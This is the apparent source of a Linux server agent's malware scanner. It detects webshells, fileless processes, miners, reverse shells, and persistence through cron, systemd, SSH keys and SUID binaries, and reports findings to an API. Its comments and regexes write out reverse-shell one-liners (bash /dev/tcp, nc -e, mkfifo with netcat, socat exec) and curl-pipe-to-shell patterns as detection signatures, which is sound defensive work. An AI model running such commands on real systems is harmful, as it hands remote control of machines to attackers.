    """Return at most one scored finding. The scan does not change the file."""
    text = data.decode("utf-8", "replace") if isinstance(data, (bytes, bytearray)) else str(data)
    scored = score_webshell(path, text)
    if scored is None:
        return []
    score, signals, snippet = scored
    item = _finding(
        "webshell.multi_signal",
        "critical" if score >= 90 else "warning",
        "webshell",
        path,
        "",
        "",
        "",
        snippet or "combined risk signals",
    )
    item["risk_score"] = min(100, score)
    item["matched_signals"] = list(signals)[:8]
    item["file_path"] = path
    return [item]


def _owner_mode(st):
    owner = str(st.st_uid)
    try:
        import pwd
        owner = pwd.getpwuid(st.st_uid).pw_name
    except (ImportError, KeyError, OSError):
        pass
    return owner, format(stat.S_IMODE(st.st_mode), "o")


def _skipped_file(path):
    norm = path.replace("\\", "/")
    if "/opt/portgate/" in norm or norm.rstrip("/").endswith("/opt/portgate"):
        return True
    if "/storage/framework/" in norm or "/storage/logs/" in norm or "/bootstrap/cache/" in norm:
        return True
    return os.path.basename(path) in SECRET_NAMES


def discover_web_roots():
    roots = []
    for candidate in ("/var/www", "/srv", "/opt"):
        if os.path.isdir(candidate):
            roots.append(candidate)
    home = "/home"
    if os.path.isdir(home):
        try:
            names = os.listdir(home)
        except OSError:
            names = []
        for name in names:
            public = os.path.join(home, name, "public_html")
            if os.path.isdir(public):
                roots.append(public)
    return roots


def malware_settings(config):
    raw = config.get("malware")
    if not isinstance(raw, dict):
        raw = {}
    roots = []
    configured = raw.get("web_roots")
    if isinstance(configured, list):
        for item in configured:
            if isinstance(item, str) and item.strip():
                roots.append(item.strip())
    if not roots:
        roots = discover_web_roots()
    state = raw.get("state_db")
    if not isinstance(state, str) or not state.strip():
        state = MALWARE_STATE_DB
    return roots, state


def _connect_state(path):
    parent = os.path.dirname(path)
    if parent:
        os.makedirs(parent, exist_ok=True)
    conn = sqlite3.connect(path, timeout=30)
    conn.execute("CREATE TABLE IF NOT EXISTS scanned_files (path TEXT PRIMARY KEY, mtime REAL NOT NULL, size INTEGER NOT NULL, sha256 TEXT NOT NULL)")
    conn.execute("CREATE TABLE IF NOT EXISTS seen_markers (kind TEXT NOT NULL, marker_key TEXT NOT NULL, sha256 TEXT NOT NULL, PRIMARY KEY (kind, marker_key))")
    # The server resolves anything a full scan leaves out, so a finding is stored with
    # its file or marker and sent again on every scan until the file changes or goes away.
    for table in ("scanned_files", "seen_markers"):
        columns = {row[1] for row in conn.execute(f"PRAGMA table_info({table})")}
        if "finding" not in columns:
            conn.execute(f"ALTER TABLE {table} ADD COLUMN finding TEXT")
            if table == "scanned_files":
                # Older state has no stored findings, so rescan every file once.
                conn.execute("DELETE FROM scanned_files")
    return conn


def _stored_findings(raw):
    if not raw:
        return []
    try:
        items = json.loads(raw)
    except (TypeError, ValueError):
        return []
    return [item for item in items if isinstance(item, dict)] if isinstance(items, list) else []


def _marker_baselining(conn, kind):
    return conn.execute("SELECT 1 FROM seen_markers WHERE kind = ? LIMIT 1", (kind,)).fetchone() is None


def _marker_findings(conn, kind, key, digest, baselining, build):
    """Findings for one marker: new on first sight after the baseline, repeated while it is unchanged."""
    row = conn.execute("SELECT sha256, finding FROM seen_markers WHERE kind = ? AND marker_key = ?", (kind, key)).fetchone()
    if row is not None and row[0] == digest:
        return _stored_findings(row[1])
    status = "added" if row is None else "changed"
    items = [] if baselining else [build(status)]
    stored = json.dumps(items) if items else None
    if row is None:
        conn.execute("INSERT INTO seen_markers (kind, marker_key, sha256, finding) VALUES (?, ?, ?, ?)", (kind, key, digest, stored))
    else:
        conn.execute("UPDATE seen_markers SET sha256 = ?, finding = ? WHERE kind = ? AND marker_key = ?", (digest, stored, kind, key))
    return items


def scan_web_roots(conn, roots):
    findings = []
    scanned = 0
    for root in roots:
        if not os.path.isdir(root):
            continue
        base_depth = os.path.abspath(root).count(os.sep)
        for dirpath, dirnames, filenames in os.walk(root):
            depth = os.path.abspath(dirpath).count(os.sep) - base_depth
            if depth >= 12:
                dirnames[:] = []
            dirnames[:] = [name for name in dirnames if name not in SKIP_DIRS]
            for name in filenames:
                if scanned >= 50000:
                    conn.commit()
                    return scanned, findings
                path = os.path.join(dirpath, name)
                allowed = OPT_EXTENSIONS if os.path.abspath(root) == "/opt" else SCRIPT_EXTENSIONS
                if _skipped_file(path) or _extension(path) not in allowed:
                    continue
                try:
                    st = os.lstat(path)
                except OSError:
                    continue
                if not stat.S_ISREG(st.st_mode):
                    continue
                scanned += 1
                cached = conn.execute("SELECT mtime, size, sha256, finding FROM scanned_files WHERE path = ?", (path,)).fetchone()
                if cached and cached[1] == st.st_size and abs(cached[0] - st.st_mtime) < 0.001:
                    findings.extend(_stored_findings(cached[3]))
                    continue
                try:
                    digest_obj = hashlib.sha256()
                    chunks = []
                    kept = 0
                    with open(path, "rb") as handle:
                        while True:
                            block = handle.read(65536)
                            if not block:
                                break
                            digest_obj.update(block)
                            if kept < MAX_SCAN_BYTES:
                                chunks.append(block)
                                kept += len(block)
                    data = b"".join(chunks)[:MAX_SCAN_BYTES]
                except OSError:
                    continue
                digest = digest_obj.hexdigest()
                owner, permissions = _owner_mode(st)
                file_findings = []
                for item in inspect_webshell(path, data):
                    item["sha256"] = digest
                    item["file_hash"] = digest
                    item["path"] = path
                    item["file_path"] = path
                    item["owner"] = owner
                    item["permissions"] = permissions
                    item["size_bytes"] = st.st_size
                    file_findings.append(item)
                findings.extend(file_findings)
                stored = json.dumps(file_findings) if file_findings else None
                if cached is None:
                    conn.execute("INSERT INTO scanned_files (path, mtime, size, sha256, finding) VALUES (?, ?, ?, ?, ?)", (path, st.st_mtime, st.st_size, digest, stored))
                else:
                    conn.execute("UPDATE scanned_files SET mtime = ?, size = ?, sha256 = ?, finding = ? WHERE path = ?", (st.st_mtime, st.st_size, digest, stored, path))
    conn.commit()
    return scanned, findings


def _read_text(path, limit=65536):
    try:
        with open(path, "rb") as handle:
            return handle.read(limit).decode("utf-8", "replace")
    except OSError:
        return ""


def scan_processes():
    findings = []
    remote_inodes = None
    proc = "/proc"
    if not os.path.isdir(proc):
        return findings
    try:
        names = os.listdir(proc)
    except OSError:
        return findings
    for name in names:
        if not name.isdigit() or len(findings) >= 50:
            continue
        base = os.path.join(proc, name)
        pid = int(name)
        try:
            exe = os.readlink(os.path.join(base, "exe"))
        except OSError:
            exe = ""
        cmdline = _read_text(os.path.join(base, "cmdline"), 4096).replace("\x00", " ").strip()
        lowered = (exe + " " + cmdline).lower()
        if "portgate/agent.py" in lowered:
            continue
        if exe.startswith(("/tmp/", "/dev/shm/", "/var/tmp/")) or "memfd:" in exe:
            findings.append(_finding("fileless.tmp_exec", "critical", "fileless", exe or base, "", "", "", os.path.basename(exe or "process"), pid))
        if exe.endswith("(deleted)"):
            findings.append(_finding("fileless.deleted_exe", "critical", "fileless", exe, "", "", "", "deleted executable still running", pid))
        environ = _read_text(os.path.join(base, "environ"), 65536)
        for entry in environ.split("\x00"):
            if entry.startswith("LD_PRELOAD="):
                library = entry.split("=", 1)[1][:160]
                findings.append(_finding("fileless.ld_preload", "critical", "fileless", library, "", "", "", "LD_PRELOAD", pid))
                break
        if any(marker in lowered for marker in MINER_MARKERS):
            findings.append(_finding("fileless.miner", "critical", "fileless", exe or base, "", "", "", "miner process", pid))
        reason = reverse_shell_reason(cmdline)
        if reason is None and os.path.basename(exe) in SHELL_NAMES:
            if remote_inodes is None:
                remote_inodes = remote_tcp_inodes()
            reason = _shell_on_tcp_socket(base, remote_inodes)
        if reason:
            findings.append(_finding("fileless.reverse_shell", "critical", "fileless", exe or base, "", "", "", reason, pid))
    return findings


SHELL_NAMES = {"sh", "bash", "dash", "zsh", "ash", "ksh", "busybox"}
_SHELL = r"(?:/bin/|/usr/bin/)?(?:ba|da|z|k)?sh\b"
REVERSE_SHELL_PATTERNS = [
    # bash -i >& /dev/tcp/203.0.113.5/4444 0>&1 (a host and a port, not just the path)
    (re.compile(r"/dev/(?:tcp|udp)/[A-Za-z0-9.\-]+/\d{1,5}"), "shell redirected to /dev/tcp"),
    # nc -e /bin/sh host port, ncat --exec, netcat -c bash
    (re.compile(r"\b(?:nc|ncat|netcat)\b[^\n]{0,80}\s(?:-[ec]|--exec|--sh-exec)\s*['\"]?" + _SHELL), "netcat running a shell"),
    # rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | sh -i 2>&1 | nc host port > /tmp/f
    (re.compile(r"mkfifo\b[^\n]{0,120}\|\s*(?:nc|ncat|netcat)\b"), "named-pipe shell over netcat"),
    # socat exec:'bash -li',pty tcp:host:port
    (re.compile(r"\bsocat\b[^\n]*\bexec:[^\n]{0,20}?" + _SHELL, re.IGNORECASE), "socat running a shell"),
]
# python -c / perl -e / ruby -e / php -r one-liners that open a socket and hand it a shell
_ONE_LINER = re.compile(r"\b(?:python[\d.]*|perl|ruby|php)\s+-[cer]\b")
_ONE_LINER_SOCKET = re.compile(r"socket|fsockopen|TCPSocket", re.IGNORECASE)
_ONE_LINER_SHELL = re.compile(r"dup2|pty\.spawn|/bin/(?:ba)?sh|exec\s*\(|STDIN->fdopen|proc_open", re.IGNORECASE)


def reverse_shell_reason(cmdline):
    """Why a command line looks like a reverse shell, or None. Mentioning /dev/tcp or
    importing socket is not enough: the command has to wire a shell to a connection."""
    if not cmdline:
        return None
    for pattern, reason in REVERSE_SHELL_PATTERNS:
        if pattern.search(cmdline):
            return reason
    for match in _ONE_LINER.finditer(cmdline):
        # Only the script after -c/-e counts, so "/bin/bash -c 'python3 -c ...'" wrappers
        # do not supply the shell themselves.
        script = cmdline[match.end():]
        if _ONE_LINER_SOCKET.search(script) and _ONE_LINER_SHELL.search(script):
            return "script one-liner giving a socket a shell"
    return None


def parse_remote_tcp_inodes(text):
    """Socket inodes of established TCP connections to a non-loopback peer (/proc/net/tcp format)."""
    inodes = set()
    for line in text.splitlines()[1:]:
        parts = line.split()
        if len(parts) < 10 or parts[3] != "01":  # 01 = ESTABLISHED
            continue
        remote = parts[2].split(":")[0]
        if remote in {"0100007F", "00000000000000000000000001000000", "0000000000000000FFFF00000100007F"}:
            continue  # 127.0.0.1 and ::1 (and v4-mapped loopback)
        if len(remote) == 8 and remote.endswith("7F"):
            continue  # rest of 127.0.0.0/8, little-endian
        inodes.add(parts[9])
    return inodes


def remote_tcp_inodes():
    inodes = set()
    for path in ("/proc/net/tcp", "/proc/net/tcp6"):
        inodes |= parse_remote_tcp_inodes(_read_text(path, 4 * 1024 * 1024))
    return inodes


def _shell_on_tcp_socket(base, remote_inodes):
    """A shell whose stdin or stdout is a TCP connection to another host. Shells started by
    Node, systemd or supervisors use pipes or local socketpairs, which are not in the set."""
    if not remote_inodes:
        return None
    for fd in ("0", "1"):
        try:
            target = os.readlink(os.path.join(base, "fd", fd))
        except OSError:
            continue
        match = re.fullmatch(r"socket:\[(\d+)\]", target)
        if match and match.group(1) in remote_inodes:
            return "shell attached to a network connection"
    return None


def scan_persistence(conn):
    findings = []
    preload = _read_text("/etc/ld.so.preload", 4096)
    if any(line.strip() and not line.strip().startswith("#") for line in preload.splitlines()):
        digest = hashlib.sha256(preload.encode("utf-8", "replace")).hexdigest()
        findings.append(_finding("rootkit.ld_preload", "critical", "rootkit", "/etc/ld.so.preload", digest, "root", "", "non-empty ld.so.preload"))
    passwd = _read_text("/etc/passwd", 200000)
    for line in passwd.splitlines():
        parts = line.split(":")
        if len(parts) < 7:
            continue
        user, _shadow, uid, _gid, _gecos, _home, shell = parts[:7]
        shell_name = os.path.basename(shell)
        if uid == "0" and user != "root":
            findings.append(_finding("persistence.uid0", "critical", "persistence", "/etc/passwd", "", user, "", "extra uid 0 account " + user))
        elif user in {"www-data", "nobody", "daemon"} and shell_name not in {"nologin", "false", "sync"}:
            findings.append(_finding("persistence.service_shell", "warning", "persistence", "/etc/passwd", "", user, "", "login shell on " + user))
    ssh_baseline = _marker_baselining(conn, "ssh_key")
    for keys_path in ["/root/.ssh/authorized_keys"]:
        _scan_authorized_keys(conn, findings, keys_path, ssh_baseline)
    home = "/home"
    if os.path.isdir(home):
        try:
            homes = os.listdir(home)
        except OSError:
            homes = []
        for name in homes:
            _scan_authorized_keys(conn, findings, os.path.join(home, name, ".ssh", "authorized_keys"), ssh_baseline)
    # Miners hide in dot-directories such as /tmp/.X25-unix or /dev/shm/.x. A plain
    # hidden file (a lock or marker) is normal, so only directories and executables count.
    for base in ("/dev", "/dev/shm", "/tmp", "/var/tmp"):
        try:
            entries = os.listdir(base)
        except OSError:
            continue
        for entry in entries:
            if not entry.startswith(".") or entry in KNOWN_DOTS or entry in {".", ".."}:
                continue
            full = os.path.join(base, entry)
            try:
                st = os.lstat(full)
            except OSError:
                continue
            if stat.S_ISDIR(st.st_mode):
                findings.append(_finding("rootkit.hidden_dot", "warning", "rootkit", full, "", "", "", "hidden directory"))
            elif stat.S_ISREG(st.st_mode) and st.st_mode & 0o111:
                findings.append(_finding("rootkit.hidden_dot", "warning", "rootkit", full, "", "", "", "hidden executable file"))
    _scan_unit_hashes(conn, findings)
    return findings


def _scan_authorized_keys(conn, findings, path, baselining):
    text = _read_text(path, 65536)
    if text == "":
        return
    for line in text.splitlines():
        stripped = line.strip()
        if not stripped or stripped.startswith("#"):
            continue
        digest = hashlib.sha256(stripped.encode("utf-8", "replace")).hexdigest()
        findings.extend(_marker_findings(
            conn, "ssh_key", path + "\n" + digest, digest, baselining,
            lambda _status, path=path, digest=digest: _finding("persistence.authorized_key", "warning", "persistence", path, digest, "", "", "new authorized_keys entry " + digest[:12]),
        ))


DOWNLOAD_EXEC_RE = re.compile(
    r"(?:curl|wget|fetch)\b[^\n]*\|\s*(?:ba|da|z)?sh\b"
    r"|base64\s+(?:-d|--decode)[^\n]*\|\s*(?:ba|da|z)?sh\b"
    r"|/dev/tcp/\d",
    re.IGNORECASE,
)


def _unit_finding(path, digest, status, text):
    match = DOWNLOAD_EXEC_RE.search(text)
    if match:
        return _finding("persistence.download_exec", "critical", "persistence", path, digest, "", "", "downloads and runs code: " + match.group(0)[:100])
    return _finding("persistence.unit_hash", "warning", "persistence", path, digest, "", "", "cron or systemd unit " + status)


def _scan_unit_hashes(conn, findings):
    baselining = _marker_baselining(conn, "unit")
    paths = []
    if os.path.isfile("/etc/crontab"):
        paths.append("/etc/crontab")
    for directory in ("/etc/cron.d", "/etc/systemd/system"):
        if not os.path.isdir(directory):
            continue
        try:
            names = os.listdir(directory)
        except OSError:
            continue
        for name in names:
            if name.startswith("portgate"):
                continue
            paths.append(os.path.join(directory, name))
    for path in paths:
        if not os.path.isfile(path):
            continue
        text = _read_text(path, 131072)
        digest = hashlib.sha256(text.encode("utf-8", "replace")).hexdigest()
        findings.extend(_marker_findings(
            conn, "unit", path, digest, baselining,
            lambda status, path=path, digest=digest, text=text: _unit_finding(path, digest, status, text),
        ))


def scan_suid():
    findings = []
    roots = ["/tmp", "/var/tmp", "/dev/shm", "/home", "/opt", "/usr/local", "/var/www", "/srv", "/root"]
    seen = 0
    for root in roots:
        if not os.path.isdir(root) or len(findings) >= 30:
            continue
        base_depth = os.path.abspath(root).count(os.sep)
        for dirpath, dirnames, filenames in os.walk(root):
            depth = os.path.abspath(dirpath).count(os.sep) - base_depth
            if depth >= 6:
                dirnames[:] = []
            dirnames[:] = [name for name in dirnames if name not in SKIP_DIRS]
            for name in filenames:
                seen += 1
                if seen > 20000 or len(findings) >= 30:
                    return findings
                path = os.path.join(dirpath, name)
                if path.startswith(ALLOWED_SUID_PREFIXES) or "/opt/portgate/" in path:
                    continue
                try:
                    st = os.lstat(path)
                except OSError:
                    continue
                if not stat.S_ISREG(st.st_mode):
                    continue
                if st.st_mode & (stat.S_ISUID | stat.S_ISGID):
                    owner, permissions = _owner_mode(st)
                    rule = "rootkit.suid" if st.st_mode & stat.S_ISUID else "rootkit.sgid"
                    findings.append(_finding(rule, "warning", "rootkit", path, "", owner, permissions, "unexpected privileged binary"))
    return findings


def collect_malware_report(config, full=True):
    roots, state_path = malware_settings(config)
    findings = scan_processes()
    files_scanned = 0
    scopes = ["fileless"]
    conn = None
    try:
        if full:
            conn = _connect_state(state_path)
            files_scanned, file_findings = scan_web_roots(conn, roots)
            findings.extend(file_findings)
            findings.extend(scan_persistence(conn))
            findings.extend(scan_suid())
            conn.commit()
            scopes = ["webshell", "fileless", "persistence", "rootkit"]
    finally:
        if conn is not None:
            conn.close()
    trimmed = []
    for item in findings[:100]:
        item["snippet"] = str(item.get("snippet") or "")[:160]
        trimmed.append(item)
    return {
        "hostname": socket.gethostname(),
        "files_scanned": files_scanned,
        "scopes": scopes,
        "findings": trimmed,
    }


def malware_api_settings(config):
    api_url = str(config.get("api_url") or "").strip().rstrip("/")
    api_token = str(config.get("malware_token") or config.get("api_token") or "").strip()
    if not api_url.startswith(("http://", "https://")):
        raise SystemExit("api_url must start with http:// or https://")
    if not api_token or any(char in api_token for char in "\r\n"):
        raise SystemExit("malware_token is missing or invalid")
    return api_url, api_token


def post_malware(config, report):
    api_url, api_token = malware_api_settings(config)
    url = api_url + MALWARE_SCAN_PATH
    payload = json.dumps(report).encode("utf-8")
    request = urllib.request.Request(
        url,
        data=payload,
        headers={
            "Content-Type": "application/json",
            "Authorization": f"Bearer {api_token}",
            "User-Agent": "portgate-agent",
        },
        method="POST",
    )
    opener = urllib.request.build_opener(_RejectRedirect)
    try:
        with opener.open(request, timeout=30) as response:
            response.read()
            print(f"malware scan posted {response.status} {url}")
    except urllib.error.HTTPError as exc:
        body = exc.read().decode("utf-8", "replace")[:500]
        raise SystemExit(f"malware scan failed: HTTP {exc.code} {body}") from None
    except urllib.error.URLError as exc:
        raise SystemExit(f"malware scan failed: {exc.reason}") from None


def run_malware(config, watch=False):
    next_full = 0
    while True:
        full = time.time() >= next_full
        try:
            post_malware(config, collect_malware_report(config, full=full))
        except SystemExit as exc:
            if not watch:
                raise
            os.write(2, f"malware scan failed: {exc}\n".encode())
        if not watch:
            return
        if full:
            next_full = time.time() + 15 * 60
        time.sleep(60)


# --- cli --------------------------------------------------------------------

def main(argv=None):
    parser = argparse.ArgumentParser(prog="portgate-agent")
    parser.add_argument("--mode", required=True, choices=("server", "ai-proxy", "all", "malware"))
    parser.add_argument("--config", default=CONFIG_PATH)
    args = parser.parse_args(argv)
    config = load_config(args.config)
    if args.mode == "malware":
        watch_file = os.path.join(os.path.dirname(os.path.abspath(args.config)), "malware.watch")
        watch = os.environ.get("PORTGATE_MALWARE_WATCH") == "1" or os.path.isfile(watch_file)
        run_malware(config, watch=watch)
        return
    if args.mode in ("server", "all"):
        post_heartbeat(config, build_snapshot())
    if args.mode == "all":
        post_malware(config, collect_malware_report(config, full=True))
    if args.mode in ("ai-proxy", "all"):
        serve_ai_proxy(config)


if __name__ == "__main__":
    main()
